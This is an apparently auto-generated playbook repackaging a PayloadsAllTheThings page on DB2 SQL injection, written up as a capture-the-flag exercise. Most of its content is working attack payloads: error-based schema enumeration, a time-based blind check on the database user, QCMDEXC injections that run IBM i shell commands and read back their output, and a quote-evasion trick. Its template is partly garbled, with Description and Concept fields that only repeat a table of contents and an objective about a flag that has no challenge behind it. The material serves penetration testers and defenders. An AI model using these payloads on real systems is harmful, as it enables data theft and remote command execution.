# DB2 Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-747C54DCFC50538B`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: SQL Injection/DB2 Injection.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/DB2%20Injection.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

DB2 Comments DB2 Default Databases DB2 Enumeration DB2 Methodology DB2 Error Based DB2 Blind Based DB2 Time Based DB2 Command Execution DB2 WAF Bypass DB2 Accounts and Privileges References

## Concept

DB2 Comments DB2 Default Databases DB2 Enumeration DB2 Methodology DB2 Error Based DB2 Blind Based DB2 Time Based DB2 Command Execution DB2 WAF Bypass DB2 Accounts and Privileges References

## Objective

Reproduce the documented solution for DB2 Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- DB2 Error Based
- DB2 Time Based
- DB2 Command Execution
- DB2 Command Execution (command 2)

## Tools

file

## Phases

### analysis: DB2 Error Based

Perform the documented DB2 Error Based step.

Documented artifact:
-- Returns all in one xml-formatted string
select xmlagg(xmlrow(table_schema)) from sysibm.tables

-- Same but without repeated elements
select xmlagg(xmlrow(table_schema)) from (select distinct(table_schema) from sysibm.tables)

-- Returns all in one xml-formatted string.
-- May need CAST(xml2clob(… AS varchar(500)) to display the result.
select xml2clob(xmelement(name t, table_schema)) from sysibm.tables

### analysis: DB2 Time Based

Heavy queries, if user starts with ascii 68 ('D'), the heavy query will be executed, delaying the response.

Documented artifact:
' and (SELECT count(*) from sysibm.columns t1, sysibm.columns t2, sysibm.columns t3)>0 and (select ascii(substr(user,1,1)) from sysibm.sysdummy1)=68

### analysis: DB2 Command Execution

The QSYS2.QCMDEXC() procedure and scalar function can be used to execute IBM i CL commands. Using the QSYS2.QCMDEXC() on IBM i (previously named AS-400), it is possibile to achieve command execution. In many cases, the command output is not returned directly. The following approach works in two steps: first, execute the command and redirect both standard output and standard error to /tmp/qsh_output.txt then, read the contents of that file using QSYS2.IFS_READ_UTF8.

Documented artifact:
'||QCMDEXC('QSH CMD(''system dspusrprf PROFILE'')')

**Expected:** output is not returned directly.

### analysis: DB2 Command Execution (command 2)

The QSYS2.QCMDEXC() procedure and scalar function can be used to execute IBM i CL commands. Using the QSYS2.QCMDEXC() on IBM i (previously named AS-400), it is possibile to achieve command execution. In many cases, the command output is not returned directly. The following approach works in two steps: first, execute the command and redirect both standard output and standard error to /tmp/qsh_output.txt then, read the contents of that file using QSYS2.IFS_READ_UTF8.

Documented artifact:
QSYS2.QCMDEXC('QSH CMD(''system dspusrprf PROFILE > /tmp/qsh_output.txt 2>&1'')')
SELECT LINE FROM TABLE(QSYS2.IFS_READ_UTF8('/tmp/qsh_output.txt',2147483647,'NONE'))

**Expected:** output is not returned directly.

### analysis: Avoiding Quotes

Perform the documented Avoiding Quotes step.

Documented artifact:
SELECT chr(65)||chr(68)||chr(82)||chr(73) FROM sysibm.sysdummy1

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `SQL Injection/DB2 Injection.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/DB2%20Injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
